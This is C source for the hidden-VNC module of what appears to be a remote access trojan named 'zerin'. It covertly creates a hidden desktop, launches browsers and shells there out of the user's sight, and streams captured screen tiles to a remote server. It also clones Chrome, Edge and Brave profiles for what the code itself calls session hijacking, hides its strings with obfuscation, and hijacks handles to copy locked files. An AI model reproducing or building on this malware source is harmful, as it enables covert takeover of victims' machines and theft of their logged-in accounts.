#include "zerin.h"
#include "dxgi_capture.h"
#include "obf_strings_gen.h"
#include <stdlib.h>
#include <string.h>
#include <stdio.h>
#include <stdarg.h>
#include <stdint.h>
#include <tlhelp32.h>
#include <winhttp.h>

#ifdef _WIN32

/* libjpeg-turbo TurboJPEG API (SIMD-accelerated, encodes BGRA natively) */
#include "turbojpeg.h"

/* ── JPEG write buffer ─────────────────────────────────────────────── */

typedef struct {
    uint8_t *data;
    size_t   len;
    size_t   cap;
} jpeg_buffer_t;

/* ── CRC32 for dirty tile detection ───────────────────────────────── */

static uint32_t crc32_table[256];
static int crc32_table_ready = 0;

static void crc32_init(void) {
    for (uint32_t i = 0; i < 256; i++) {
        uint32_t c = i;
        for (int j = 0; j < 8; j++)
            c = (c & 1) ? (0xEDB88320u ^ (c >> 1)) : (c >> 1);
        crc32_table[i] = c;
    }
    crc32_table_ready = 1;
}

/* ── Tile grid for dirty-rect detection ──────────────────────────── */

#define TILE_SIZE        128
#define HVNC_TILE_SIZE   64
#define MAX_TILE_COLS    64   /* ceil(4096/64) for adaptive tiles + hVNC */
#define MAX_TILE_ROWS    40   /* ceil(2560/64) for adaptive tiles + hVNC */
#define MAX_TILES        (MAX_TILE_COLS * MAX_TILE_ROWS)

#define FRAME_TYPE_TILED   0x01
#define TILE_CODEC_JPEG      0x01
#define TILE_CODEC_RLE_SOLID 0x02

typedef struct {
    uint32_t hash;
    uint8_t  is_solid;
    uint8_t  r, g, b;
} tile_state_t;

typedef struct {
    int           cols, rows;
    int           width, height;
    int           tile_size;        /* 128 for VNC, 64 for hVNC */
    DWORD         last_keyframe_tick; /* periodic full CRC32 invalidation */
    tile_state_t  current[MAX_TILES];
    tile_state_t  prev[MAX_TILES];
    uint8_t      *raw_pixels;    /* persistent full-screen RGB buffer (GDI path) */
    size_t        raw_cap;
    int           stride;        /* width * 3 (RGB) or width * 4 (BGRA direct) */
    uint8_t      *tile_tmp;      /* TILE_SIZE * TILE_SIZE * 3 temp for JPEG encode */
    const uint8_t *bgra_ptr;    /* mapped DXGI BGRA buffer (zero-copy path) */
    int            bgra_pitch;   /* row pitch from DXGI mapping */
    /* Persistent DIB for hVNC (avoids per-frame GDI alloc/free) */
    HDC       persist_hdc;
    HBITMAP   persist_hbm;
    uint8_t  *persist_dib_bits;  /* direct BGRA pointer from CreateDIBSection */
    int       persist_dib_w;
    int       persist_dib_h;
    int       persist_dib_pitch;
    /* Persistent JPEG buffer for tile encoding */
    jpeg_buffer_t tile_jpeg;
    /* Selective window capture tracking (hVNC) */
    HWND      prev_win_stack[32];
    int       prev_win_count;
    DWORD     last_full_capture_tick;
    RECT      prev_win_rects[32]; /* previous window positions — detect window moves */
    /* DXGI dirty tile mask: when set, skip CRC32 for clean tiles */
    uint8_t   dxgi_dirty[MAX_TILES];  /* 1 = dirty (need CRC + encode), 0 = clean (skip) */
    int       use_dxgi_dirty;         /* 1 = dxgi_dirty[] is valid this frame */
    /* TurboJPEG compressor instance (SIMD-accelerated) */
    tjhandle  tj_compressor;
    /* Motion-adaptive quality tracking */
    int       prev_dirty_pct;     /* previous frame's dirty tile percentage */
    int       effective_quality;  /* smoothed effective quality (moves 1/4 toward target) */
    /* Adaptive tile sizing (VNC only — hVNC stays 64px) */
#define DIRTY_HISTORY_LEN 8
    int       dirty_history[DIRTY_HISTORY_LEN]; /* ring buffer of dirty % */
    int       dirty_history_idx;
    int       dirty_history_count;
    /* Per-window bitmap cache (hVNC only — avoids repeated PrintWindow) */
#define MAX_WIN_CACHE 8
    struct {
        HWND    hwnd;              /* Window identity */
        HDC     hdc;               /* Compatible DC for this window's bitmap */
        HBITMAP hbm;               /* DIB section */
        uint8_t *bits;             /* Direct pixel pointer */
        int     w, h;              /* Window size when captured */
        DWORD   capture_tick;      /* When last PrintWindow'd */
        BOOL    needs_recapture;   /* Marked dirty by input */
        uint32_t content_hash;     /* CRC32 of DIB bits — detect actual content changes */
        int      stable_count;     /* consecutive unchanged captures (for adaptive backoff) */
    } win_cache[MAX_WIN_CACHE];
    int win_cache_count;
} tile_grid_t;

static void tile_grid_init(tile_grid_t *g) {
    memset(g, 0, sizeof(*g));
    g->tj_compressor = tjInitCompress();
}

static void tile_grid_free(tile_grid_t *g) {
    free(g->raw_pixels);  g->raw_pixels = NULL;
    free(g->tile_tmp);    g->tile_tmp = NULL;
    g->raw_cap = 0;
    g->bgra_ptr = NULL;
    g->bgra_pitch = 0;
    /* Persistent DIB cleanup */
    if (g->persist_hbm) { DeleteObject(g->persist_hbm); g->persist_hbm = NULL; }
    if (g->persist_hdc) { DeleteDC(g->persist_hdc); g->persist_hdc = NULL; }
    g->persist_dib_bits = NULL;
    g->persist_dib_w = 0;
    g->persist_dib_h = 0;
    /* Persistent tile JPEG */
    free(g->tile_jpeg.data); g->tile_jpeg.data = NULL;
    g->tile_jpeg.len = 0; g->tile_jpeg.cap = 0;
    /* TurboJPEG compressor */
    if (g->tj_compressor) { tjDestroy(g->tj_compressor); g->tj_compressor = NULL; }
    /* Window bitmap cache */
    for (int i = 0; i < g->win_cache_count; i++) {
        if (g->win_cache[i].hbm) DeleteObject(g->win_cache[i].hbm);
        if (g->win_cache[i].hdc) DeleteDC(g->win_cache[i].hdc);
    }
    g->win_cache_count = 0;
}

/* Ensure persistent 32-bit BGRA DIB section exists at the given size.
   Reuses across frames; only recreates if resolution changes. */
static void tile_grid_ensure_dib(tile_grid_t *g, int w, int h) {
    if (g->persist_dib_w == w && g->persist_dib_h == h &&
        g->persist_hdc && g->persist_hbm)
        return;

    /* Clean up old */
    if (g->persist_hbm) { DeleteObject(g->persist_hbm); g->persist_hbm = NULL; }
    if (g->persist_hdc) { DeleteDC(g->persist_hdc); g->persist_hdc = NULL; }
    g->persist_dib_bits = NULL;

    HDC hdc_screen = GetDC(NULL);
    g->persist_hdc = CreateCompatibleDC(hdc_screen);
    ReleaseDC(NULL, hdc_screen);
    if (!g->persist_hdc) return;

    BITMAPINFO bmi;
    memset(&bmi, 0, sizeof(bmi));
    bmi.bmiHeader.biSize = sizeof(BITMAPINFOHEADER);
    bmi.bmiHeader.biWidth = w;
    bmi.bmiHeader.biHeight = -h;  /* top-down */
    bmi.bmiHeader.biPlanes = 1;
    bmi.bmiHeader.biBitCount = 32;
    bmi.bmiHeader.biCompression = BI_RGB;

    void *bits = NULL;
    g->persist_hbm = CreateDIBSection(g->persist_hdc, &bmi,
                                       DIB_RGB_COLORS, &bits, NULL, 0);
    if (!g->persist_hbm) {
        DeleteDC(g->persist_hdc);
        g->persist_hdc = NULL;
        return;
    }

    SelectObject(g->persist_hdc, g->persist_hbm);
    g->persist_dib_bits = (uint8_t *)bits;
    g->persist_dib_w = w;
    g->persist_dib_h = h;
    g->persist_dib_pitch = w * 4;  /* BGRA, no padding at 32bpp */
}

/* ── Per-window bitmap cache helpers (hVNC) ───────────────────────── */

/* Find a cached entry by HWND, returns index or -1 */
static int win_cache_find(tile_grid_t *g, HWND hwnd) {
    for (int i = 0; i < g->win_cache_count; i++) {
        if (g->win_cache[i].hwnd == hwnd)
            return i;
    }
    return -1;
}

/* Allocate (or reuse) a cache entry for the given HWND at the given size.
   Creates a DIB section for the window. Returns index or -1 on failure. */
static int win_cache_alloc(tile_grid_t *g, HWND hwnd, int ww, int wh) {
    int idx = win_cache_find(g, hwnd);

    /* If entry exists but size changed, free the old DIB */
    if (idx >= 0 && (g->win_cache[idx].w != ww || g->win_cache[idx].h != wh)) {
        if (g->win_cache[idx].hbm) DeleteObject(g->win_cache[idx].hbm);
        if (g->win_cache[idx].hdc) DeleteDC(g->win_cache[idx].hdc);
        g->win_cache[idx].hdc = NULL;
        g->win_cache[idx].hbm = NULL;
        g->win_cache[idx].bits = NULL;
    }

    /* Need a new slot? */
    if (idx < 0) {
        if (g->win_cache_count < MAX_WIN_CACHE) {
            idx = g->win_cache_count++;
        } else {
            /* Evict oldest entry (lowest capture_tick) */
            DWORD oldest_tick = MAXDWORD;
            int oldest_idx = 0;
            for (int i = 0; i < MAX_WIN_CACHE; i++) {
                if (g->win_cache[i].capture_tick < oldest_tick) {
                    oldest_tick = g->win_cache[i].capture_tick;
                    oldest_idx = i;
                }
            }
            idx = oldest_idx;
            if (g->win_cache[idx].hbm) DeleteObject(g->win_cache[idx].hbm);
            if (g->win_cache[idx].hdc) DeleteDC(g->win_cache[idx].hdc);
        }
        memset(&g->win_cache[idx], 0, sizeof(g->win_cache[idx]));
        g->win_cache[idx].hwnd = hwnd;
    }

    /* Create DIB section if needed */
    if (!g->win_cache[idx].hdc) {
        HDC hdc_screen = GetDC(NULL);
        g->win_cache[idx].hdc = CreateCompatibleDC(hdc_screen);
        ReleaseDC(NULL, hdc_screen);
        if (!g->win_cache[idx].hdc) return -1;

        BITMAPINFO bmi;
        memset(&bmi, 0, sizeof(bmi));
        bmi.bmiHeader.biSize = sizeof(BITMAPINFOHEADER);
        bmi.bmiHeader.biWidth = ww;
        bmi.bmiHeader.biHeight = -wh;  /* top-down */
        bmi.bmiHeader.biPlanes = 1;
        bmi.bmiHeader.biBitCount = 32;
        bmi.bmiHeader.biCompression = BI_RGB;

        void *bits = NULL;
        g->win_cache[idx].hbm = CreateDIBSection(g->win_cache[idx].hdc, &bmi,
                                                   DIB_RGB_COLORS, &bits, NULL, 0);
        if (!g->win_cache[idx].hbm) {
            DeleteDC(g->win_cache[idx].hdc);
            g->win_cache[idx].hdc = NULL;
            return -1;
        }
        SelectObject(g->win_cache[idx].hdc, g->win_cache[idx].hbm);
        g->win_cache[idx].bits = (uint8_t *)bits;
        g->win_cache[idx].w = ww;
        g->win_cache[idx].h = wh;
    }
    return idx;
}

/* PrintWindow into the per-window cache DC. No SetViewportOrgEx needed
   since the cache DC is window-sized (origin is (0,0)). */
static void win_cache_capture(tile_grid_t *g, int idx, HWND hwnd) {
    BOOL pw_ok = PrintWindow(hwnd, g->win_cache[idx].hdc, 0x00000002 /* PW_RENDERFULLCONTENT */);
    int ww = g->win_cache[idx].w;
    int wh = g->win_cache[idx].h;

    if (pw_ok && ww > 100 && wh > 100) {
        /* Blank-check: sample 3 points for all-white (PrintWindow returned blank) */
        COLORREF c1 = GetPixel(g->win_cache[idx].hdc, ww / 3, wh / 3);
        COLORREF c2 = GetPixel(g->win_cache[idx].hdc, ww / 2, wh / 2);
        COLORREF c3 = GetPixel(g->win_cache[idx].hdc, ww * 2 / 3, wh * 2 / 3);
        if (c1 == 0x00FFFFFF && c2 == 0x00FFFFFF && c3 == 0x00FFFFFF) {
            HDC hdc_win = GetDC(hwnd);
            if (hdc_win) {
                BitBlt(g->win_cache[idx].hdc, 0, 0, ww, wh, hdc_win, 0, 0, SRCCOPY);
                ReleaseDC(hwnd, hdc_win);
            }
        }
    } else if (!pw_ok) {
        HDC hdc_win = GetDC(hwnd);
        if (hdc_win) {
            BitBlt(g->win_cache[idx].hdc, 0, 0, ww, wh, hdc_win, 0, 0, SRCCOPY);
            ReleaseDC(hwnd, hdc_win);
        }
    }

    /* Content hash: CRC32 over every 4th row to detect actual changes */
    if (g->win_cache[idx].bits && ww > 0 && wh > 0) {
        if (!crc32_table_ready) crc32_init();
        uint32_t crc = 0xFFFFFFFF;
        int row_bytes = ww * 4;
        for (int row = 0; row < wh; row += 4) {
            const uint8_t *p = g->win_cache[idx].bits + (size_t)row * row_bytes;
            for (int b = 0; b < row_bytes; b++)
                crc = crc32_table[(crc ^ p[b]) & 0xFF] ^ (crc >> 8);
        }
        crc ^= 0xFFFFFFFF;
        if (crc == g->win_cache[idx].content_hash) {
            if (g->win_cache[idx].stable_count < 12)
                g->win_cache[idx].stable_count++;
        } else {
            g->win_cache[idx].content_hash = crc;
            g->win_cache[idx].stable_count = 0;
        }
    }

    g->win_cache[idx].capture_tick = GetTickCount();
    g->win_cache[idx].needs_recapture = FALSE;
}

/* Remove entries for windows that no longer exist, freeing their GDI objects */
static void win_cache_cleanup(tile_grid_t *g) {
    for (int i = g->win_cache_count - 1; i >= 0; i--) {
        if (!IsWindow(g->win_cache[i].hwnd)) {
            if (g->win_cache[i].hbm) DeleteObject(g->win_cache[i].hbm);
            if (g->win_cache[i].hdc) DeleteDC(g->win_cache[i].hdc);
            /* Compact: move last entry to this slot */
            if (i < g->win_cache_count - 1)
                g->win_cache[i] = g->win_cache[g->win_cache_count - 1];
            g->win_cache_count--;
        }
    }
}

/* ── VNC state ─────────────────────────────────────────────────────── */

typedef struct {
    char        token[128];
    char        server_url[ZERIN_MAX_URL_LEN];
    char        user_agent[256];
    volatile LONG running;
    int         quality;
    int         target_fps;
    int         screen_w;
    int         screen_h;
    /* WinHTTP handles (own session, separate from beacon) */
    HINTERNET   session;
    HINTERNET   connect;
    wchar_t     host[512];
    INTERNET_PORT port;
    BOOL        use_tls;
    uint64_t    frame_number;
    /* hVNC fields */
    BOOL        is_hvnc;
    HDESK       hidden_desktop;
    wchar_t     desktop_name[64];
    HANDLE      job_object;
    HWND        last_target_window;
    /* WebSocket transport */
    BOOL            use_websocket;
    HINTERNET       ws_handle;
    HANDLE          ws_recv_thread;
    HANDLE          ws_input_evt;
    CRITICAL_SECTION ws_input_lock;
    uint8_t        *ws_input_data;
    size_t          ws_input_len;
    volatile LONG   ws_connected;
    /* Input timing for conditional redraw */
    DWORD           last_input_tick;
    /* Persistent WebSocket send buffer */
    uint8_t        *ws_send_buf;
    size_t          ws_send_cap;
    /* Capture method: 0=auto, 1=DXGI, 2=GDI */
    int             capture_method;
} vnc_state_t;

/* ── Double-buffer pipeline (regular VNC only) ────────────────────── */

typedef struct {
    CRITICAL_SECTION lock;
    HANDLE           frame_ready_evt;   /* capture → network */
    HANDLE           frame_sent_evt;    /* network → capture (initially signaled) */
    jpeg_buffer_t    frame_buf;
    int              width, height;
    volatile LONG    alive;
} vnc_pipeline_t;

/* hVNC capture thread context — separate thread on the hidden desktop
   captures frames and hands them to the main VNC thread (which stays
   on the default desktop so WinHTTP networking works correctly).
   Also handles input events since PostMessage/WindowFromPoint are
   desktop-scoped and must run on the hidden desktop. */
typedef struct {
    HDESK          desktop;
    vnc_state_t   *vnc;
    jpeg_buffer_t  jpeg;         /* capture thread's working JPEG buffer */
    tile_grid_t    grid;         /* persistent tile state for dirty detection */
    int            width, height;
    int            result;       /* last capture result */
    /* Double-buffer pipeline (replaces request/done events) */
    HANDLE         frame_ready_evt;  /* capture → main: frame available */
    HANDLE         frame_sent_evt;   /* main → capture: done sending */
    jpeg_buffer_t  pipe_buf;         /* pipeline buffer for main thread */
    CRITICAL_SECTION pipe_lock;      /* protects pipe_buf swap */
    int            pipe_width, pipe_height;
    volatile LONG  alive;
    /* Input forwarding: main thread copies input data here under lock,
       capture thread processes it at the start of each cycle. */
    CRITICAL_SECTION input_lock;
    uint8_t       *input_data;
    size_t         input_len;
} hvnc_capture_ctx_t;

static vnc_state_t *g_vnc = NULL;
static HANDLE g_vnc_thread = NULL;
static dxgi_ctx_t *g_dxgi_ctx = NULL;

/* ── URL parsing (local copy — http.c's parse_url is static) ──────── */

static int to_wide(const char *src, wchar_t *dst, size_t dst_chars) {
    return MultiByteToWideChar(CP_UTF8, 0, src, -1, dst, (int)dst_chars);
}

static int vnc_parse_url(const char *url, wchar_t *host, size_t host_chars,
                         INTERNET_PORT *port, BOOL *use_tls) {
    const char *p = url;
    *use_tls = FALSE;

    if (strncmp(p, "https://", 8) == 0) {
        *use_tls = TRUE;
        *port = 443;
        p += 8;
    } else if (strncmp(p, "http://", 7) == 0) {
        *port = 80;
        p += 7;
    } else {
        return -1;
    }

    char host_narrow[512];
    const char *host_end = strchr(p, '/');
    const char *port_sep = strchr(p, ':');

    if (port_sep && (!host_end || port_sep < host_end)) {
        size_t hlen = (size_t)(port_sep - p);
        if (hlen >= sizeof(host_narrow)) return -1;
        memcpy(host_narrow, p, hlen);
        host_narrow[hlen] = '\0';
        long pval = strtol(port_sep + 1, NULL, 10);
        if (pval > 0 && pval <= 65535)
            *port = (INTERNET_PORT)pval;
    } else {
        size_t hlen = host_end ? (size_t)(host_end - p) : strlen(p);
        if (hlen >= sizeof(host_narrow)) return -1;
        memcpy(host_narrow, p, hlen);
        host_narrow[hlen] = '\0';
    }

    to_wide(host_narrow, host, host_chars);
    return 0;
}

/* ── Diagnostic logging ───────────────────────────────────────────── */

#ifdef _DEBUG
static void vnc_log(const char *fmt, ...) {
    char buf[512];
    va_list args;
    va_start(args, fmt);
    vsnprintf(buf, sizeof(buf), fmt, args);
    va_end(args);
    OutputDebugStringA(buf);
    printf("%s", buf);
    fflush(stdout);
    /* Also append to a log file so we can capture output remotely */
    {
        static HANDLE hLog = INVALID_HANDLE_VALUE;
        if (hLog == INVALID_HANDLE_VALUE) {
            char path[MAX_PATH];
            DWORD len = GetEnvironmentVariableA("USERPROFILE", path, MAX_PATH);
            if (len > 0 && len < MAX_PATH - 30)
                lstrcatA(path, "\\Desktop\\zerin_vnc.log");
            else
                lstrcpyA(path, "zerin_vnc.log");
            hLog = CreateFileA(path, GENERIC_WRITE, FILE_SHARE_READ,
                NULL, CREATE_ALWAYS, FILE_ATTRIBUTE_NORMAL, NULL);
        }
        if (hLog != INVALID_HANDLE_VALUE) {
            DWORD written;
            WriteFile(hLog, buf, lstrlenA(buf), &written, NULL);
            FlushFileBuffers(hLog);
        }
    }
}
#define VNC_LOG(...) vnc_log(__VA_ARGS__)
#else
#define VNC_LOG(...) ((void)0)
#endif

/* ── hVNC helpers ──────────────────────────────────────────────────── */

static void hvnc_generate_desktop_name(wchar_t *name, size_t len) {
    LARGE_INTEGER counter;
    QueryPerformanceCounter(&counter);
    DWORD tick = GetTickCount();
    DWORD pid = GetCurrentProcessId();
    uint64_t seed = (uint64_t)counter.QuadPart ^ ((uint64_t)tick << 16) ^ ((uint64_t)pid << 32);

    /* Simple LCG for random hex chars */
    static const wchar_t hex[] = L"0123456789abcdef";
    wchar_t hex_part[17];
    for (int i = 0; i < 16; i++) {
        seed = seed * 6364136223846793005ULL + 1442695040888963407ULL;
        hex_part[i] = hex[(seed >> 32) & 0xF];
    }
    hex_part[16] = L'\0';

    _snwprintf(name, len, L"Desktop_%ls", hex_part);
    name[len - 1] = L'\0';
}

static int hvnc_create_desktop(vnc_state_t *vnc) {
    hvnc_generate_desktop_name(vnc->desktop_name, 64);

    vnc->hidden_desktop = CreateDesktopW(
        vnc->desktop_name,
        NULL, NULL, 0,
        GENERIC_ALL,
        NULL
    );
    if (!vnc->hidden_desktop) {
        VNC_LOG("[hVNC] CreateDesktopW failed: %lu\n", GetLastError());
        return -1;
    }

    /* Create Job Object to track all child processes */
    vnc->job_object = CreateJobObjectW(NULL, NULL);
    if (!vnc->job_object) {
        VNC_LOG("[hVNC] CreateJobObjectW failed: %lu\n", GetLastError());
        CloseDesktop(vnc->hidden_desktop);
        vnc->hidden_desktop = NULL;
        return -1;
    }

    /* Kill all processes when job handle is closed */
    JOBOBJECT_EXTENDED_LIMIT_INFORMATION jeli;
    memset(&jeli, 0, sizeof(jeli));
    jeli.BasicLimitInformation.LimitFlags = JOB_OBJECT_LIMIT_KILL_ON_JOB_CLOSE;
    SetInformationJobObject(vnc->job_object, JobObjectExtendedLimitInformation,
                            &jeli, sizeof(jeli));

    VNC_LOG("[hVNC] Created hidden desktop: %ls\n", vnc->desktop_name);
    return 0;
}

/* Context passed to the short-lived launcher thread */
typedef struct {
    HDESK       desktop;
    HANDLE      job_object;
    wchar_t     desktop_name[64];
    wchar_t     cmdline_w[1024];
    int         result;
    DWORD       error;
} hvnc_launch_ctx_t;

/* Forward declaration (defined after hvnc_cleanup) */
static int hvnc_fix_taskbar_position(int screen_w, int screen_h);

/* Launcher thread: runs on a fresh thread with NO windows attached,
   so SetThreadDesktop() will succeed.  This is the only reliable way
   to get console processes (cmd, powershell) to create their console
   host (conhost.exe) on the hidden desktop.  The beacon thread has
   WinHTTP windows attached and can never switch desktops. */
static DWORD WINAPI hvnc_launcher_thread(LPVOID param) {
    hvnc_launch_ctx_t *ctx = (hvnc_launch_ctx_t *)param;

    /* Bind this thread to the hidden desktop FIRST */
    if (!SetThreadDesktop(ctx->desktop)) {
        ctx->error = GetLastError();
        ctx->result = -1;
        return 1;
    }

    wchar_t full_desktop[128];
    _snwprintf(full_desktop, 128, L"WinSta0\\%ls", ctx->desktop_name);
    full_desktop[127] = L'\0';

    /* Log the actual command line being launched */
    {
        char narrow_cmd[1024];
        WideCharToMultiByte(CP_ACP, 0, ctx->cmdline_w, -1,
                            narrow_cmd, sizeof(narrow_cmd), NULL, NULL);
        VNC_LOG("[hVNC-launch] cmdline: %s\n", narrow_cmd);
    }

    STARTUPINFOW si;
    PROCESS_INFORMATION pi;
    memset(&si, 0, sizeof(si));
    memset(&pi, 0, sizeof(pi));
    si.cb = sizeof(si);
    si.lpDesktop = full_desktop;
    si.dwFlags = STARTF_USESHOWWINDOW;
    si.wShowWindow = SW_SHOWMAXIMIZED;

    BOOL ok = CreateProcessW(
        NULL, ctx->cmdline_w, NULL, NULL, FALSE,
        CREATE_SUSPENDED,
        NULL, NULL, &si, &pi
    );

    if (!ok) {
        ctx->error = GetLastError();
        ctx->result = -1;
        return 1;
    }

    AssignProcessToJobObject(ctx->job_object, pi.hProcess);
    ResumeThread(pi.hThread);

    /* Wait for the process to create its main window, then maximize it.
       Explorer and browsers ignore STARTUPINFO's wShowWindow, so we
       must actively find and maximize their windows after creation. */
    WaitForInputIdle(pi.hProcess, 5000);
    Sleep(500);  /* extra time for window creation */

    /* Check if the process is still alive after WaitForInputIdle */
    DWORD exit_code = 0;
    GetExitCodeProcess(pi.hProcess, &exit_code);
    VNC_LOG("[hVNC-launch] PID=%lu exit_code=%lu (259=STILL_ACTIVE)\n",
            (unsigned long)pi.dwProcessId, (unsigned long)exit_code);

    /* If parent died (Chromium multi-process handoff), enumerate child
       processes in our Job Object to see if a browser process survived */
    if (exit_code != 259) {
        VNC_LOG("[hVNC-launch] Parent exited — scanning job for child processes...\n");
        HANDLE snap = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
        if (snap != INVALID_HANDLE_VALUE) {
            PROCESSENTRY32W pe;
            pe.dwSize = sizeof(pe);
            int found = 0;
            if (Process32FirstW(snap, &pe)) {
                do {
                    if (pe.th32ProcessID == pi.dwProcessId) continue;
                    HANDLE hProc = OpenProcess(PROCESS_QUERY_INFORMATION, FALSE,
                                               pe.th32ProcessID);
                    if (hProc) {
                        BOOL in_job = FALSE;
                        IsProcessInJob(hProc, ctx->job_object, &in_job);
                        if (in_job) {
                            char narrow_exe[260];
                            WideCharToMultiByte(CP_ACP, 0, pe.szExeFile, -1,
                                                narrow_exe, sizeof(narrow_exe),
                                                NULL, NULL);
                            DWORD child_exit = 0;
                            GetExitCodeProcess(hProc, &child_exit);
                            VNC_LOG("[hVNC-launch]   child PID=%lu exe='%s' exit=%lu\n",
                                    (unsigned long)pe.th32ProcessID,
                                    narrow_exe, (unsigned long)child_exit);
                            found++;
                        }
                        CloseHandle(hProc);
                    }
                } while (Process32NextW(snap, &pe));
            }
            CloseHandle(snap);
            VNC_LOG("[hVNC-launch] Found %d child process(es) in job\n", found);

            /* If children exist, give them time to create windows */
            if (found > 0) {
                VNC_LOG("[hVNC-launch] Waiting 3s for child windows...\n");
                Sleep(3000);
            }
        }
    }

    /* Maximize ALL visible windows on this desktop (not just parent PID,
       since Chromium's browser process is a child with a different PID) */
    {
        HWND hwnd = GetTopWindow(NULL);
        while (hwnd) {
            if (IsWindowVisible(hwnd)) {
                RECT wr;
                GetWindowRect(hwnd, &wr);
                int ww = wr.right - wr.left;
                int wh = wr.bottom - wr.top;
                /* Only maximize actual app windows, skip tiny/system windows */
                if (ww > 200 && wh > 200) {
                    char cls[128] = {0};
                    GetClassNameA(hwnd, cls, sizeof(cls));
                    /* Skip desktop and taskbar */
                    if (strcmp(cls, "Progman") != 0 &&
                        strcmp(cls, "Shell_TrayWnd") != 0 &&
                        strcmp(cls, "UAC Input Indicator") != 0 &&
                        strcmp(cls, "UAC_InputIndicatorOverlayWnd") != 0) {
                        ShowWindow(hwnd, SW_SHOWMAXIMIZED);
                        VNC_LOG("[hVNC-launch] Maximized '%s' %dx%d\n", cls, ww, wh);
                    }
                }
            }
            hwnd = GetWindow(hwnd, GW_HWNDNEXT);
        }
    }

    /* Fix taskbar position to bottom after process launch */
    {
        int sw = GetSystemMetrics(SM_CXSCREEN);
        int sh = GetSystemMetrics(SM_CYSCREEN);
        if (sw > 0 && sh > 0)
            hvnc_fix_taskbar_position(sw, sh);
    }

    CloseHandle(pi.hThread);
    CloseHandle(pi.hProcess);

    ctx->result = 0;
    ctx->error = 0;
    return 0;
}

/* Try to resolve a bare executable name to a full path by checking
   common install locations.  Returns 1 if resolved (buf filled), 0 if not. */
/* ── Browser profile cloning for session hijacking ───────────────── */

typedef struct {
    const char *exe;
    const char *profile_subpath;  /* Relative to LOCALAPPDATA */
} browser_profile_info_t;

/* Runtime-decrypted browser profile paths */
static char _vnc_bp_chrome[64], _vnc_bp_edge[64], _vnc_bp_brave[64];
static browser_profile_info_t browser_profile_map[4];
static int _vnc_bp_init = 0;

static void vnc_init_browser_profiles(void) {
    if (_vnc_bp_init) return;
    obf_decrypt_to(OBF_CHROME_USERDATA, _vnc_bp_chrome, sizeof(_vnc_bp_chrome));
    obf_decrypt_to(OBF_EDGE_USERDATA, _vnc_bp_edge, sizeof(_vnc_bp_edge));
    obf_decrypt_to(OBF_BRAVE_USERDATA, _vnc_bp_brave, sizeof(_vnc_bp_brave));
    browser_profile_map[0] = (browser_profile_info_t){ "chrome.exe",  _vnc_bp_chrome };
    browser_profile_map[1] = (browser_profile_info_t){ "msedge.exe",  _vnc_bp_edge };
    browser_profile_map[2] = (browser_profile_info_t){ "brave.exe",   _vnc_bp_brave };
    browser_profile_map[3] = (browser_profile_info_t){ NULL, NULL };
    _vnc_bp_init = 1;
}

/* Directories to skip during profile cloning (too large, not needed) */
static int should_skip_clone(const char *name) {
    static const char *skip[] = {
        "Cache", "Code Cache", "GPUCache", "GpuCache", "ShaderCache",
        "Service Worker", "DawnGraphiteCache", "DawnWebGPUCache",
        "optimization_guide_model_store", "BrowserMetrics",
        "Crashpad", "blob_storage", "File System",
        "GCM Store", "VideoDecodeStats", "component_crx_cache",
        NULL
    };
    for (int i = 0; skip[i]; i++) {
        if (_stricmp(name, skip[i]) == 0) return 1;
    }
    return 0;
}

/* ── Handle hijacking for locked file copying ────────────────────── */

#define SYS_EXTENDED_HANDLE_INFO  0x40
#define NT_STATUS_INFO_LEN_MISMATCH ((LONG)0xC0000004L)

typedef LONG (NTAPI *fn_NtQuerySystemInformation)(
    ULONG, PVOID, ULONG, PULONG);

typedef struct {
    PVOID      Object;
    ULONG_PTR  UniqueProcessId;
    ULONG_PTR  HandleValue;
    ULONG      GrantedAccess;
    USHORT     CreatorBackTraceIndex;
    USHORT     ObjectTypeIndex;
    ULONG      HandleAttributes;
    ULONG      Reserved;
} SYS_HANDLE_ENTRY_EX;   /* 40 bytes on x64 */

typedef struct {
    ULONG_PTR          NumberOfHandles;
    ULONG_PTR          Reserved;
    SYS_HANDLE_ENTRY_EX Handles[1];
} SYS_HANDLE_INFO_EX;

/* Restart Manager types (defined manually for MinGW compatibility) */
typedef struct { DWORD dwProcessId; FILETIME ProcessStartTime; } RM_UPROC;
typedef struct {
    RM_UPROC Process;
    WCHAR    strAppName[256];
    WCHAR    strServiceShortName[64];
    DWORD    ApplicationType;
    DWORD    AppStatus;
    DWORD    TSSessionId;
    BOOL     bRestartable;
} RM_PINFO;

typedef DWORD (WINAPI *fn_RmStartSession)(DWORD*, DWORD, WCHAR[]);
typedef DWORD (WINAPI *fn_RmRegisterResources)(DWORD, UINT, LPCWSTR[], UINT,
    RM_UPROC[], UINT, LPCWSTR[]);
typedef DWORD (WINAPI *fn_RmGetList)(DWORD, UINT*, UINT*, RM_PINFO[], LPDWORD);
typedef DWORD (WINAPI *fn_RmEndSession)(DWORD);

static void wpath_lower(wchar_t *s) {
    for (; *s; s++)
        if (*s >= L'A' && *s <= L'Z') *s += 32;
}

/* Get PIDs that have a file locked using Restart Manager API */
static int get_locking_pids(const wchar_t *filepath, DWORD *pids, int max_pids) {
    char rm_dll[24];
    obf_decrypt_to(OBF_RSTRTMGR_DLL, rm_dll, sizeof(rm_dll));
    HMODULE hRm = LoadLibraryA(rm_dll);
    obf_wipe(rm_dll, sizeof(rm_dll));
    if (!hRm) return 0;

    fn_RmStartSession rmStart = (fn_RmStartSession)
        GetProcAddress(hRm, "RmStartSession");
    fn_RmRegisterResources rmReg = (fn_RmRegisterResources)
        GetProcAddress(hRm, "RmRegisterResources");
    fn_RmGetList rmList = (fn_RmGetList)
        GetProcAddress(hRm, "RmGetList");
    fn_RmEndSession rmEnd = (fn_RmEndSession)
        GetProcAddress(hRm, "RmEndSession");

    if (!rmStart || !rmReg || !rmList || !rmEnd) {
        FreeLibrary(hRm);
        return 0;
    }

    DWORD session;
    WCHAR sesskey[33] = {0};
    if (rmStart(&session, 0, sesskey) != ERROR_SUCCESS) {
        FreeLibrary(hRm);
        return 0;
    }

    LPCWSTR files[] = { filepath };
    if (rmReg(session, 1, files, 0, NULL, 0, NULL) != ERROR_SUCCESS) {
        rmEnd(session);
        FreeLibrary(hRm);
        return 0;
    }

    UINT needed = 0, count = 0;
    DWORD reason = 0;
    rmList(session, &needed, &count, NULL, &reason);

    int result = 0;
    if (needed > 0) {
        RM_PINFO *procs = (RM_PINFO *)calloc(needed, sizeof(RM_PINFO));
        if (procs) {
            count = needed;
            if (rmList(session, &needed, &count, procs, &reason) == ERROR_SUCCESS) {
                for (UINT i = 0; i < count && result < max_pids; i++)
                    pids[result++] = procs[i].Process.dwProcessId;
            }
            free(procs);
        }
    }

